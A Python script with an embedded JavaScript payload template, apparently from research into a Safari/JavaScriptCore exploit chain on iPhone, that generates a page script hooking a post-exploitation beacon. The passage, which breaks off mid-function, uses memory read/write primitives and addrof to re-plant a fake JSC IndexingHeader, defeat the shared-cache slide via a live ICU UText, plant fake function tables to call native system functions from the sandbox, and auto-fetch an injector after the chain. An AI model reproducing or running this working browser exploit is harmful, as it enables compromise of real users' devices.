#!/usr/bin/env python3
"""airpage.py -- the Air's native-call page glue (nc-native.js).

The vPhone pwn delivered rows to a page through a ws hub (`pwn.py` +
`w18-gcquiet6.html`).  The Air has no hub: its chain page
(`w18-gcquiet4-gck-quiet2-pq.html`) serves itself, reaches READY inside one
document and then returns.  So the rows are not *delivered* here, they are
*generated into* one small script that the page loads as a same-origin
`<script src="/nc-native.js">` (server.py `?nc=1`), and that script hangs the
row run off the page's own terminal beacon.

Why the beacon and not a page edit
----------------------------------
The proven `quiet2` page is untouched.  Its success path ends

    beacon(PLTAG+'/pl/arr', ...)           <- V's butterfly is still XA and the
    write64(arrCell+0x08n,Barr);              fake 512 MiB IndexingHeader is
    beacon(PLTAG+'/pl/restored', ...)         still what makes the window work
    beacon(PLTAG+'/budget', ...)
    GCFLUSH(); QEND(); return;

so the glue runs the rows *inside* the `/pl/arr` call, synchronously -- no
event-loop turn between the veto and the first plant, and before the page's
`write64(arrCell+0x08n,Barr)` has had a chance to convert `ARR` to
ArrayStorage (RESEARCH.md §1.6.2; the nc38a `/pl/gckill_ad` and
`pl/restored` evidence in RESEARCH.md §1.6.1).

`/pl/restored` is still accepted, but only as a *late* fallback: by then the
page has already destroyed the window, so the glue reports `nc/latehook` with
its read-only diagnostics and plants nothing.

Two routes reach that call, and either one is enough:

  * nc38, the primary route: the page's `beacon()` ends with
    `if (NCB) { try { NCB(tag,text); } catch(e){} }`, where NCB is
    `window.__ncBeacon` when the URL carried `?nc=1` and this file had already
    defined it.  server.py injects `<script src="/nc-native.js">` before the
    page's own `<script>`, so `window.__ncBeacon` exists at parse time and no
    timer or poll is needed.  nc37a showed why this had to be explicit: the
    page's own call sites kept invoking its top-level `function beacon`
    binding after `window.beacon` had been reassigned, so a wrapper could not
    see the terminal beacons at all.
  * the nc37 fallback: a short poll (`arm()`) wraps `window.beacon` whenever
    that does intercept.  Both routes share one `armed` flag, so the row run
    happens at most once.

The page calls the hook at the END of `beacon()`, i.e. after the beacon's own
bytes are on their way, so `/pl/arr` cannot be lost to a row that faults;
with `?nc=1` absent NCB is null and that call site costs one falsy test, which
is the whole default-path change.

What it plants, and the only addresses in it
--------------------------------------------
Everything comes from `offsets.resolve(model, build)`; the generated file
contains no cache address that the table does not carry.  Per document:

  * a 14-double ArrayWithDouble whose butterfly is `Tb` (0x70 = the real
    `UTextFuncs` size, which is what the site-A rows' `mapOffsetToNative` and
    the three live `pf` copies need);
  * one `Intl.Segmenter` clone per row, whose UText the row finds and gates on
    (magic 0x345ad82c) before it writes anything.  The glue reads that UText
    through *two* measured chains (the iterator cell and the segments cell,
    both `+0x10` -> UBreakIterator) and *two* measured forms of the RBBI's
    fText (`bi+0x88` embedded, or `[bi+0x88]` a pointer to it), so a build
    that moved one of them still yields the live pFuncs (`nc/slide` `ust=`);
  * the geteuid slot's live qword, whose masked value is reported, together
    with the 8 bytes at it, so the DERIVED 24A437 row is confirmed by the device
    in the same draw that uses it (`nc/glue`).

The row set is the RC4 4-call demo (`sitea.build`, tags rc4_ls0/rc4_op/
rc4_ls1/euid) plus one read-only slot row (`nc/st`) that reports st2/qword/PAC
for `_stat64` and `_geteuid` *before* anything is planted.  The two stat rows
are READ-ONLY `_stat64("/etc/hosts", B)` (the file exists and is read-allowed
in the WebContent sandbox -- RESEARCH.md §4.4.3 Q3/Q4-D2), so `CH=1` with real
mode/size/times is the expected verdict on both; the `_open` marker row keeps
`/tmp/afr`, and its reported `cnt` is `chunkOffset` (the walk counter at
`ut+0x28`), never an fd (RESEARCH.md §4.4.3 Q2).  Every direct-mode row plants x1
(`u+0x10`) before the path qwords and gates the terminator post-arm
(`e:'term'`), the RESEARCH.md §4.4.3 Q1 fix for the `/tmp/afr\x01` clobber.

Two things the nc38a roll showed have to be repaired first, and both are
read-mostly diagnostics until every gate passes (RESEARCH.md §1.6.2):

  * the fake IndexingHeader at `XA-8` is clobbered by the time the page emits
    `/pl/arr` (`ARR.length` is 131073 instead of 0x04000000), which kills every
    in-window read the page's own `read64` closure serves -- including the
    prims `addrof` that ends in it.  The glue re-plants the header through the
    primitive's retarget path, verifies it with `ARR.length`, and re-plants it
    between rows (`nc/win`); `addrof` also has a window-independent route
    (`H[0]=o` then one retarget read at `Hbuf`) that is self-checked against
    `w18info.evCell` (`nc/diag`).  The re-plant is a *verified* ladder (SubQ
    Savant #2, RESEARCH.md §1.6.3): a rung is only attempted when
    the IndexingHeader below it is plausible, and only accepted when the qword
    reads back as the planted header -- otherwise JSC would have grown V's
    butterfly while `write64Any` still returned true.  No rung => `ok=0`,
    fail closed, header untouched;
  * the dyld shared-cache slide `S_live` is per boot on hardware (16 KiB
    aligned, < 0x20000000), so a static slot VA is not the live slot.  The
    glue derives `S_live` from the live UText `pFuncs` (`ut+0x38`) minus the
    table's static `pf`, and *confirms* it against the table's own `_stat64`
    slot (`nc/slide`); every slot address and every expected target then
    carries `+ S`.  The proposal is derived from `pf` *before* any cache
    address is used, and the static slot VA is never read at all (on a slid
    boot it is an invalid read that no primitive can catch); the `+/-16`
    sweep only runs for an accepted, 16 KiB-aligned proposal.  When neither
    chain yields a pFuncs, a bounded scan of the cells addrof just returned
    (and of the RBBI objects they name) looks for the ICU magic and for any
    qword in the pFuncs band, and every candidate is still only *tested* by
    the one `slot + prop` read -- so a candidate costs a read, never a plant,
    and a wrong static `pf` is corrected by the confirmation instead of
    stopping the run (nc43a: `pf=n`, the chain was incomplete).  `nc/slide`
    prints every link of every chain (`c1/bi/u/mg/pf1`, `cs/sb/su/smg/spf`,
    `c2/bi2/u2/mg2/pf2`, `ut/ust/ux`, `cad/cnt/scr`), so one roll says where
    it broke.  The `_geteuid` stub check fails closed on a null read.

The on-device evidence panel (SubQ advisory #2, items 1-3 and 5)
----------------------------------------------------------------
The rows are only evidence if someone can see them on the phone.  So the same
generated script builds one static, plain-DOM log panel -- but *after* the
landing, never inside it:

  * the panel is built in a `setTimeout(..., 0)` callback queued when the row
    run ends (and again, as a one-shot backstop, when the page's
    `/pl/restored` beacon is seen).  The landing task runs the rows at
    `/pl/arr`, restores the butterfly, emits `/pl/restored` and `QEND()`s all
    in one synchronous task, so the queued callback only runs after the page
    has restored and gone quiet.  Before that instant the glue creates no DOM
    at all: nothing re-clobbers XA-8 before the hook, and the full row run at
    `/pl/arr` is byte-for-byte the one the pwn sees;
  * the panel appends **no `<style>` element** (that was a
    `Style::Scope::scheduleUpdate` source, fired inside the hook call before
    the page's restore).  Every panel element carries an inline `style`
    attribute instead, so no stylesheet is ever inserted or invalidated;
  * it is **hidden by default**: with `?show=1` absent, no node, no string and
    no timer beyond `arm()` is created.  With `show=1` the panel is built
    detached, and attached only when the run carries *proof* that the page
    survived the landing (`window.__rep.p >= 1`, the page's own repair probe,
    or `window.__pg.g`, this file's verified gate).  Attaching detaches the
    run DOM first (`document.body.replaceChildren(panel)`) and only then
    lifts the `<html>` `display:none` that `isoQuiesce()` leaves behind
    (page:244), so the forced style/layout pass walks `html -> body -> panel`
    instead of the damaged page tree.  Both modes are documented in
    RESEARCH.md §1.6.4.

It is a log, not a control surface: no buttons, no inputs, no extra timers, no
navigation, and no new API object.  The footer says what *is* the attach
surface -- the primitives the page already installs (`read64Any`,
`write64Any`, `read64`/`write64`, `addrof`/`fakeobj`, `window.__fake`,
`window.__D`) and `window.__nc.runRow(i)` -- to be called by hand from the
Safari Web Inspector.  After the landing, `runRow(0)` (the read-only slot
probe) is the only unrestricted re-entry: a second heal would retarget XA-8
and leave `V.butterfly = XA`, destroying `Barr`.

    python3 native-call/airpage.py --out nc-native.js          # generate
    python3 native-call/airpage.py --check                     # verify nc-native.js is in sync
"""
from __future__ import annotations

import argparse
import json
import sys
from pathlib import Path

_HERE = str(Path(__file__).resolve().parent)
if _HERE not in sys.path:
    sys.path.insert(0, _HERE)
import emit     # noqa: E402
import marker   # noqa: E402   # the RC4 demo's path/flags, for the panel text
import offsets  # noqa: E402
import sitea    # noqa: E402

ROOT = Path(__file__).resolve().parent.parent
DEFAULT_OUT = ROOT / "nc-native.js"
CAP = 2048                      # the proven per-command cap
RC4 = ("rc4_ls0", "rc4_op", "rc4_ls1", "euid")
# the nc122 identity batch (RESEARCH.md §4.4.1): the euid recipe verbatim,
# one callee per row, each gate fail-closed on its own DERIVED cell
ID = ("id_e2", "id_u", "id_g", "id_eg")
# the nc122 HS batch (RESEARCH.md §4.4.1): the /etc/hosts content read,
# read-only, two pivot rows sharing window.FY (hs3 dropped -- its negative
# lseek was a NaN double write64Any refuses)
HS = ("hs1", "hs2")
# the nc122 CW row (2.3 P4): _getcwd locates the only writable directory
CW = ("cw",)
# the nc122 UR batch (2.3 S5): /dev/urandom read = the getentropy capability
# without a getentropy slot (none is callable); read-only
UR = ("ur1", "ur2")
# the nc122 AC batch (2.3 P2): _access through site A only (PV discards the
# return), map_offset="access" -- the measured short-circuit form; "callee"
# WEDGED the main thread 2/2 on Guava (the BreakCache tail never converges
# on a 0/-1 return -- RESEARCH.md).  Kept LAST in the page order:
# a residual wedge here costs nothing after it.
#
# F3 DISAMBIGUATION (RESEARCH.md: gqsysval003/004 booked of=0 on ALL
# four ac rows -- identical payloads).  The sink mechanics say of IS a real
# site-A store of _access's w0 (of0=0x100 -> of=0 is a store; a walk wash
# would RAISE chunkOffset, never reset it), and containing(i)'s durable
# last sink is following(i) -- x1 = i exactly (the tail's re-seek via the
# REAL access slot answers 0, and setNativeIndex(0) with start=1 hits
# `index < chunkNativeStart` -> site B -> NO store).  So the four of=0 are
# consistent with real _access answers IF Guava's /etc/hosts is
# owner-writable by the renderer (st_uid was never measured).  Two rows
# settle it:
#   ac_dn  F_OK on a NONEXISTENT path (/etc/n122-nope): access(2) answers
#          -1 (ENOENT) for ANY mode/permission -- of=ffffffff PROVES the
#          sink carries real _access returns; of=0 would prove the row is
#          reading the ICU access-slot short-circuit 0 (vacuous).  This is
#          THE channel proof and it is sandbox-independent (a sandbox deny
#          is also -1).
#   ac_xv  X_OK on /etc/hosts (containing(1): preceding(2)=W_OK,
#          following(1)=X_OK): a 0644 file is not executable, so of=
#          ffffffff is GUARANTEED BY MODE -- separates mode-deny from
#          path-deny; together with ac_dn it proves the x1 channel is
#          mode-dependent and real.  (ac_hw's W_OK is owner-dependent --
#          that is why rc4_ls0 now reports st_uid/st_gid.)
AC = ("ac_cf", "ac_cfd", "acw_hw", "acw_hx", "acw_tw")

# SR6 (RESEARCH.md §4.4.2): lstat64 (the sq-slab cell proof), readlink (the
# 1-byte probe class: x2 is chunkNativeLimit, bounded), mkstemp (the kernel
# RENDERS the name into the staged buffer -- the readback is the answer;
# Air's /private/tmp denial reads as the UNRENDERED template), rename (a->b
# in /private/tmp, stat/unlink/re-stat).
SR6 = ("ls1", "rd1", "ms1", "rn1")

PRE = r"""
(function () {
  "use strict";
  var TBL = __TBL__;
  var ROWS = __ROWS__;
  var META = __META__;
  var NTAG = "nc";
  var armed = 0, tries = 0;

  /* ---- evidence, captured while the rows run (still no DOM) -------------
     BL/BV/BN  every beacon this file sends: tag + payload, in order.  They are
               the same strings the pwn's classifier receives.
     RR/RT     each row's return string and its wall time in ms.
     These empty arrays are the only objects this file allocates before
     /pl/restored: they are created at parse time, long before any plant. */
  var BL = [], BV = [], BN = 0, RR = [], RT = [], UI = null;
  var t0 = 0, t1 = 0, BOOM = null;
  var restored = 0;             /* the page's /pl/restored was seen */
  var uiQ = 0;                  /* the panel's queued task is armed once */
  /* A2 (RESEARCH.md §1.7.1): the page's quiet-mode reports
     /q1../qN (QMODE 2: the ordered stage ids + relative ms of the post-/D
     quiet window, one /q flush after the install handoff and one at the end
     of the run), stashed for the panel's quiet-window section.  Same
     discipline as BL/BV: parse-time empty arrays, bounded -- at most 4
     entries, payload cut at 900 chars, no DOM, no timer, no beacon; the
     capture is two strings and two stores inside the hook the page already
     calls, so the wire and the row run are untouched. */
  var QSEEN = [];

  /* The panel is OPT-IN: `show=1` in the page's query string.  Read at parse
     time (no DOM, no allocation).  With it absent this file builds nothing
     and appends nothing, ever -- a roll that passed repair is untouched. */
  var SHOW = (function () {
    try {
      var q = (window.location && window.location.search) || "";
      return /(?:^|[?&])show=1(?:&|$)/.test(q) ? 1 : 0;
    } catch (e) { return 0; }
  })();

  function now() {
    if (typeof performance !== "undefined" && performance &&
        typeof performance.now === "function") { return performance.now(); }
    return Date.now();
  }

  /* ---- nc38/nc41: the page's explicit hook -------------------------------
     nc37a landed the whole chain and still produced zero nc/* beacons: the
     arm() poll below *did* reassign window.beacon, but the page's own call
     sites kept invoking its top-level `function beacon` binding, so the
     wrapper never saw the terminal beacons.  The page now calls back here
     itself (`beacon()` ends with `if (NCB) { try { NCB(tag,text); }
     catch(e){} }`, NCB = window.__ncBeacon when the URL carried ?nc=1 and
     this function existed when the page script ran).

     This definition is the first statement the glue executes, and server.py
     injects /nc-native.js before the page's own <script>, so __ncBeacon is a
     property of window before the page parses a line: no poll, no timer, no
     dependence on what a global identifier binds to.

     Two tags matter, and *which one fires first* is the nc41 fix
     (RESEARCH.md §1.6.2):

       /pl/arr       emitted by the page immediately BEFORE its
                     `write64(arrCell+0x08n,Barr)`.  Here V's m_butterfly is
                     still XA -- the fake window is the one the chain planted --
                     and the page's indexed restore has not yet converted ARR
                     to ArrayStorage.  The rows run here.
       /pl/restored  emitted AFTER that restore.  Accepted only as a late
                     fallback (an older page): the glue reports nc/latehook
                     with its read-only diagnostics and plants nothing, because
                     by then the page has already destroyed V's shape.

     The page calls the hook at the END of beacon(), i.e. after the bytes are
     on their way, so the tag is never lost to a row that faults; the rows then
     run synchronously inside that same beacon call.  `armed` is shared with
     arm(): whichever route fires first runs runOnce, the other is a no-op, so
     it runs once.

     nc/hook is the one diagnostic tag this file adds: it proves the hook ran
     even if the row run dies before its first bc().  Its payload names the
     route ("arr" | "restored") and, on the wrapper path, "wrap/" before it. */
  function hit(tag) {
    if (typeof tag !== "string") return 0;
    if (tag.slice(-7) === "/pl/arr") return 1;
    /* the page restored its butterfly here: from this instant V.butterfly is
       Barr, so a re-heal would destroy it (runRow/run below, item 5) */
    if (tag.slice(-12) === "/pl/restored") { restored = 1; return 2; }
    return 0;
  }
  function fire(kind, route) {
    armed = 1;
    try {
      if (typeof window.beacon === "function") {
        window.beacon(NTAG + "/hook", route + (kind === 1 ? "arr" : "restored"));
      }
    } catch (e) {}
    try { runOnce(kind === 2); } catch (e) {
      try { window.beacon(NTAG + "/throw", String(e && e.stack || e).slice(0, 240)); } catch (x) {}
    }
  }
  window.__ncBeacon = function (tag, text) {
    /* A2: stash the /qN reports BEFORE the hook gates (they are not /pl/arr
       or /pl/restored, so hit() would return 0 and drop them).  The test
       asserts this ordering: capture first, gate second. */
    if (QSEEN.length < 4 && /\/q[1-9]$/.test(tag)) {
      try {
        QSEEN.push(String(tag).slice(-2) + " " +
                   String(text).slice(0, 900));
      } catch (e) {}
    }
    var kind = hit(tag);
    if (!kind) return;
    if (armed) { if (kind === 2) queueUI(); return; }
    fire(kind, "");
  };

  /* Fallback, kept from nc37 -- and still correct if it ever does intercept:
     `armed` makes the two routes one-shot together.  Nothing below depends on
     this assignment having any effect on the page's own calls. */
  /* Auto-Halfboard is ON by default when the glue is loaded on a `?nc=1`
     chain page: at QEND (after the chain completes) it fetches the injector.
     `?halfauto=0` opts out (read at parse time, no DOM, no allocation).
     Nothing is fetched while the chain runs; manual Halfboard injection
     (tools/halfboard_inject.js via eval) is unchanged and does not use this
     hook.  The default was flipped back on after the stale-origin cause of
     AIR-HALFBOARD-AUTO was fixed and manual injection was proven on Air. */
  var HALFAUTO = (function () {
    try {
      var q = (window.location && window.location.search) || "";
      return /(?:^|[?&])halfauto=0(?:&|$)/.test(q) ? 0 : 1;
    } catch (e) { return 0; }
  })();
  var SYSEXTRAS = (function () {
    try {
      var q = (window.location && window.location.search) || "";
      return /(?:^|[?&])sysextras=0(?:&|$)/.test(q) ? 0 : 1;
    } catch (e) { return 0; }
  })();
  var halfWrapDone = 0;
  function arm() {
    var ready = false;
    if (typeof window.beacon === "function") {
      ready = true;
      if (!halfWrapDone) {
        if (!HALFAUTO && !SYSEXTRAS) {
          halfWrapDone = 1;             /* both opt-outs: never wrap __ncFbBoot */
        } else {
          try {
            var fbb = window.__ncFbBoot;
            if (typeof fbb === "function") {
              if (!fbb.__ncHalfWrap) {
                var wrapFb = function () {
                  try { return fbb.apply(this, arguments); }
                  finally {
                    try { if (SYSEXTRAS) ncSysExtras(); } catch (e) {}
                    try { if (HALFAUTO) ncHalfboard(); } catch (e) {}
                  }
                };
                wrapFb.__ncHalfWrap = 1;
                window.__ncFbBoot = wrapFb;
              }
              halfWrapDone = 1;
            } else {
              /* __ncFbBoot is declared late in the page script; keep polling
                 with the same arm() timer until it exists. */
              ready = false;
            }
          } catch (e) {}
        }
      }
      if (!window.beacon.__ncwrap) {
        var orig = window.beacon;
        var wrap = function (tag, text) {
          try { orig(tag, text); } catch (e) {}
          try {
            var kind = hit(tag);
            if (!kind) return;
            if (armed) { if (kind === 2) queueUI(); return; }
            fire(kind, "wrap/");
          } catch (e) {
            try { orig(NTAG + "/throw", String(e && e.stack || e).slice(0, 240)); } catch (x) {}
          }
        };
        wrap.__ncwrap = 1;
        window.beacon = wrap;
      }
    }
    if (!ready && ++tries < 24000) setTimeout(arm, 25);
  }

  /* The row run itself.  Every beacon tag the pwn already knows keeps its
     meaning; the additions are read-only diagnostics plus the two repairs the
     nc38a roll proved are needed (RESEARCH.md §1.6.2):
       nc/diag   the window's shape before anything is written (ARR.length, the
                 qword at XA-8, prims addrof, the window-independent addrof
                 self-checked against w18info.evCell);
       nc/win    the VERIFIED IndexingHeader re-plant: length before/after,
                 the qword after, the number of stores it took, which ladder
                 rung it had to enter at, and the qword below XA-8 that
                 licensed the first store;
       nc/diag2  addrof/Tb after the re-plant;
       nc/slide  S_live from the live UText pFuncs (proposed from pf alone,
                 then confirmed on the table's own _stat64 slot at slot+cS;
                 the static slot VA is never read);
       nc/noslide, nc/latehook, nc/noxa: fail-closed stops.
     Every stop goes through bail(), the single exit, so the decimals of a
     row that did run are never lost.  Nothing here touches the DOM. */
  function runRows(late) {
    var B = window.beacon, M = 0x7fffffffffn, S = 0n, i, p, s, ts;
    function bc(tag, box) {
      var t = (box == null) ? "" : String(box);
      BL[BN] = tag; BV[BN] = t; BN++;             /* evidence copy, same string */
      try { B(NTAG + "/" + tag, t); } catch (e) {}
      /* the page queues beacons from /D to its terminal boundary; flush after
         every row so a renderer that dies in the next row still leaves this one. */
      try { if (typeof window.beaconFlush === "function") window.beaconFlush(); } catch (e) {}
    }
    function hx(v) { return (v == null) ? "n" : "0x" + v.toString(16); }

    /* ---- the summary every stop can reach -------------------------------
       `nc/sum` is the decimal reading of the rows that ran (see the block
       after the row loop).  `bail()` is the single exit of the row run: it
       sends that same line first when there is anything to say and then the
       stop tag.  Every stop today happens before the first row, so no path
       grows a beacon -- but a stop *after* a row (the per-row heal, below)
       can no longer drop the decimals a human needs. */
    function bail(tag, box) {
      s = sumline();
      if (s) bc("sum", s);
      bc(tag, box);
    }
    function sumline() {
      var out = [], k, dm, dl, j;
      for (k = 0; k < ROWS.length; k++) {
        dm = decode(k, RR[k]);
        dl = declist(dm.meta, dm.map);
        for (j = 0; j < dl.length; j++) {
          out.push(ROWS[k][0] + "." + dl[j][0] + "=" + dl[j][1]);
        }
      }
      /* the entry cap is the wire's own budget (beacon0 cuts at 3400
         encoded); 120 covers every dec entry of all 19 rows (~900 chars) */
      return out.length ? out.slice(0, 120).join(":") : "";
    }

    if (!window.w18ready) return bail("notready", window.w18status);
    var R = window.read64Any, W = window.write64Any, A = window.addrof;
    if (typeof R !== "function" || typeof W !== "function" || typeof A !== "function") {
      return bail("noapi", typeof R + "/" + typeof W + "/" + typeof A);
    }
    window.__rr = R;

    /* ---- the window's own numbers, from the install's record ------------ */
    var ARR = window.__ARR, HJ = window.__H;
    var XA = null, HB = null, EVc = null;
    try { XA = BigInt(window.w18info.base); } catch (e) { XA = null; }
    if (XA == null) return bail("noxa", typeof window.w18info);
    try { HB = BigInt(window.w18info.Hbuf); } catch (e) { HB = null; }
    try { EVc = BigInt(window.w18info.evCell); } catch (e) { EVc = null; }

    var F8 = new Float64Array(1), U8 = new BigUint64Array(F8.buffer);
    function bits(x) { F8[0] = x; return U8[0]; }
    function alen() { try { return Number(ARR.length); } catch (e) { return -1; } }
    function wOK() { return alen() === PUB; }
    var HDR = 0x2000000020000000n, PUB = 0x20000000,
        GRAIN = 0x3fffn, SMAX = 0x20000000n,
        /* a live dyld-shared-cache pointer: the cache is rebased at
           0x180000000 and every anchored 24A437/24A446 image (targets included)
           is below 0x400000000.  Anything else is not a pFuncs. */
        PFMIN = 0x180000000n, PFMAX = 0x400000000n;

    /* ---- a raw 8-byte read that does not use the page's read64 closure ----
       `retarget(a)` writes V's m_butterfly through P2 (layout independent),
       one element-0 read then yields the 8 bytes at `a` as a double, and
       `restorePtr()` puts V back at XA.  It is prims' own rr() path minus the
       `inside(a) -> wr -> winRead` shortcut, which is exactly the step that
       dies when the fake IndexingHeader at XA-8 is not the planted one. */
    /* (RT/RP are NOT the evidence arrays above: those are BL/BV/RR/RT, so the
       two primitive handles get their own names.) */
    var RTG = window.retarget, RSP = window.restorePtr;
    var RIDX = ["0", "1", "2", "3"];
    function rawK(a, k) {
      if (typeof RTG !== "function" || typeof RSP !== "function" || ARR == null) return null;
      var v;
      try { if (!RTG(a)) return null; } catch (e) { return null; }
      try { v = ARR[RIDX[k]]; } catch (e) { v = null; }
      try { RSP(); } catch (e) {}
      return (typeof v === "number") ? bits(v) : null;
    }
    var WINEND = XA + BigInt(PUB) * 8n;
    function rawR(a) {
      /* nc66: read the qword at a using element k with butterfly a-8k, so the
         IndexingHeader may be any plausible qword at a-8(k+1).  On Air the
         post-repair JSC heap is in the 0x74c... cage and a cell field at
         cell+0x10 used to fail k=0 when m_butterfly at cell+8 was 0;
         k=1 stands on the cell's own JSCell header at cell.  When the window
         header is verified and a is inside [XA, XA+PUB*8), use the page's own
         read64 closure first (no local header needed, exact raw qword). */
      if (a == null) return null;
      if ((a >> 56n) === 0n && wOK() && a >= XA && a < WINEND) {
        try { var wv = window.read64(a);
              if (wv != null) return BigInt(wv); } catch (e) {}
      }
      for (var k = 0; k < 4; k++) {
        var base = (k === 0) ? a : (a - 8n * BigInt(k));
        if (base < 0n) break;
        var r = rawK(base, k);
        if (r !== null) return r;
      }
      return null;
    }
    /* addrof without the window: H's butterfly (Hbuf) is a real JSC butterfly
       whose IndexingHeader is JSC's own, so `H[0] = o` followed by one raw read
       at Hbuf is the cell pointer -- prims' addrof's two steps, with the page
       read64 replaced by rawR.  Validated once against w18info.evCell, the
       event cell the page published. */
    function ownAddrof(o) {
      if (ARR == null || HB == null || HJ == null) return null;
      try { HJ[0] = o; } catch (e) { return null; }
      return rawR(HB);
    }
    var adOK = 0;
    if (EVc != null && HB != null && window.__EV) {
      try { adOK = (ownAddrof(window.__EV) === EVc) ? 1 : 0; } catch (e) { adOK = 0; }
    }
    function cellOf(o) {
      var c = adOK ? ownAddrof(o) : null;
      if (c == null) { try { c = A(o); } catch (e) { c = null; } }
      return c;
    }

    /* ---- 1. the window's shape, read-only ------------------------------- */
    var T0 = [0.5], ad0 = null, len0 = alen();
    try { ad0 = A(T0); } catch (e) {}
    bc("diag", ["len=" + len0, "h=" + hx(rawR(XA - 8n)), "ad=" + hx(ad0),
                "own=" + hx(adOK ? ownAddrof(T0) : null), "xa=" + hx(XA),
                "hb=" + hx(HB), "ev=" + hx(EVc)].join(":"));
    if (late) return bail("latehook", "len=" + len0);

    /* ---- 2. re-plant the fake IndexingHeader at XA-8 ---------------------
       nc38a: by /pl/arr the qword at XA-8 is no longer 0x0400000004000000
       (`ARR.length` read 131073 instead of 0x20000000), so every in-window
       read the page's closure serves returns undefined and prims' addrof dies
       inside it.  The store is an element-0 write with V.butterfly := a, so it
       goes *through* the IndexingHeader at a-8; walk a short ladder down
       first, then plant the header itself, and verify with ARR.length (which
       reads that very qword through JSC).

       SubQ Savant #2: an unverified plant is not a plant.  If the header at
       a-8 is absent/implausible, JSC takes putByIndexBeyondVectorLength ->
       ensureLength and GROWS V's butterfly; the store then lands in the grown
       buffer while write64Any still returns true, so the old ladder could call
       a rung "done" without touching a at all -- and each such store relocates
       the window further.  So every rung is read first (`h8 = rawR(a-8)`, and
       only a word that could pass for an IndexingHeader -- publicLength >= 1
       and vectorLength >= 1 -- opens it), and every store is read back
       (`rawR(a) === HDR`); the first miss aborts the ladder and leaves the
       header alone.  No rung standing on anything => ok=0, fail closed. */
    var steps = 0, rung = 0;
    function plausible(h) {
      /* the two 32-bit halves of a JSC IndexingHeader: publicLength,
         vectorLength.  Both must be non-zero for an indexed store to stay in
         place instead of growing the buffer. */
      return h != null && (h >> 32n) >= 1n && (h & 0xffffffffn) >= 1n;
    }
    function plant(a) {
      steps++;
      if (!plausible(rawR(a - 8n))) return -1;   /* JSC would grow: refuse */
      var ok = false;
      try { ok = (W(a, HDR) === true); } catch (e) { ok = false; }
      if (!ok) return -1;
      /* the only proof: the qword at a is the header now.  A grown butterfly
         makes this false even though W() returned true. */
      return (rawR(a) === HDR) ? 1 : -1;
    }
    function heal() {
      var k, a, base = -1, r;
      if (wOK()) return 1;
      /* the deepest rung we may enter is the one whose predecessor already
         carries a passable header (rung k writes XA-8k, needs XA-8(k+1)) */
      for (k = 5; k >= 2; k--) {
        if (plausible(rawR(XA - 8n * BigInt(k + 1)))) { base = k; break; }
      }
      if (base < 0 && plausible(rawR(XA - 16n))) base = 1;
      if (base < 0) return 0;
      rung = base;
      for (k = base; k >= 1; k--) {
        a = XA - 8n * BigInt(k);
        if (rawR(a) === HDR) continue;           /* rung already carries it */
        r = plant(a);
        if (r !== 1) return 0;                   /* abort on the first miss */
      }
      return wOK() ? 1 : 0;
    }
    var w = heal();
    bc("win", ["len0=" + len0, "len1=" + alen(), "h=" + hx(rawR(XA - 8n)),
               "ok=" + w, "st=" + steps, "rung=" + rung,
               "h16=" + hx(rawR(XA - 16n))].join(":"));

    /* ---- 3. the fake table: 14 doubles (0x70), butterfly = Tb ------------ */
    var T = [], Tc = null, Tb = null, ad2 = null;
    for (i = 0; i < 14; i++) T.push(0.5 + i);
    try { ad2 = A(T); } catch (e) {}
    Tc = cellOf(T);
    Tb = (Tc == null) ? null : rawR(Tc + 8n);
    bc("diag2", ["ad=" + hx(ad2), "adok=" + adOK, "own=" + hx(Tc),
                 "tb=" + hx(Tb), "len=" + alen()].join(":"));
    if (Tb == null || (Tb & 7n) !== 0n) return bail("notb", hx(Tb));

    /* ---- 4. the live UText: two measured chains, two measured forms ------
       24A446 (vPhone) proved two ways to the same native object:

         segments cell +0x10 -> UBreakIterator (the RBBI), and
         iterator cell +0x10 -> the same RBBI (the clone a row plants)

       and that the RBBI's fText -- `[bi+0x88]`, the operand site A's
       `utext_setNativeIndex` is reached with -- is EITHER the UText itself
       (EMBEDDED: `add x0,x19,#0x88` in RuleBasedBreakIterator::preceding) or a
       POINTER to it (the static form; emit.CONTAINING_BODY reads both as c1
       and c2).  nc43a read the iterator cell only, and only the embedded form,
       and got `pf=n`: the chain it read was incomplete, not wrong (the live pf
       is the one number that roll needed and did not print).

       So every chain is read, both forms, and the first that presents the ICU
       magic 0x345ad82c at a UText header wins.  `ust` names the winner.  Every
       read is at an address a cell addrof just returned, or at an address such
       a cell names (the RBBI candidate at +0x10), so a fault is not possible
       on the chain the device has always had; the *pointer* form of fText is
       only dereferenced when it passes the same-cage/adjacency test (an
       arbitrary qword that merely looks like a pointer is never read). */
    var TXT = "", MAGIC = 0x345ad82cn,
        HIMIN = 0x100000000n, HIEND = 0x1000000000000n;
    for (i = 0; i < 200; i++) TXT += "a! ";
    var s1 = new Intl.Segmenter("en", { granularity: "sentence" }),
        s2 = new Intl.Segmenter("en", { granularity: "sentence" }),
        g1 = s1.segment(TXT), g2 = s2.segment(TXT),
        it1 = g1[Symbol.iterator](), it2 = g2[Symbol.iterator]();
    function rq(a) { return (a == null) ? null : rawR(a); }
    function pm(v) { return (v == null) ? null : (v & M); }
    function isMagic(v) { return v != null && (v & 0xffffffffn) === MAGIC; }
    function isHeapPtr(v) {
      v = pm(v);
      return v != null && (v & 7n) === 0n && v >= HIMIN && v < HIEND;
    }
    function isPfPtr(v) {
      v = pm(v);
      return v != null && (v & 7n) === 0n && v >= PFMIN && v < PFMAX;
    }
    var CAGES = [];
    function cageOf(v) {
      var c, j;
      v = pm(v);
      if (v == null) return null;
      c = v >> 32n;                       /* a JSC gigacage is 4 GiB aligned */
      for (j = 0; j < CAGES.length; j++) if (CAGES[j] === c) return c;
      CAGES.push(c);
      return c;
    }
    function cageIn(v) {
      var c, j;
      if (v == null) return 0;
      c = v >> 32n;
      for (j = 0; j < CAGES.length; j++) if (CAGES[j] === c) return 1;
      return 0;
    }
    function near(a, b) {
      if (a == null || b == null) return 0;
      return ((a > b) ? (a - b) : (b - a)) < 0x40000000n;
    }
    /* an address this glue is willing to READ (never to trust with a plant):
       a qword that is 8-aligned, in the heap band, and either in a cage a cell
       or the window already proved or adjacent to the object that named it. */
    function readOk(v, from) {
      v = pm(v); from = pm(from);
      if (!isHeapPtr(v)) return 0;
      return (near(v, from) || cageIn(v)) ? 1 : 0;
    }
    /* the UText as the RBBI at `bi` presents it, embedded or by pointer */
    function layoutOf(biRaw, tag) {
      var f, m, fc;
      if (!isHeapPtr(biRaw)) return null;
      /* keep biRaw's MTE tag byte for address arithmetic (biRaw+0x88 stays in
         the same allocation); pm() is only for bounds/range tests. */
      f = rq(biRaw + 0x88n);
      if (isMagic(f)) {
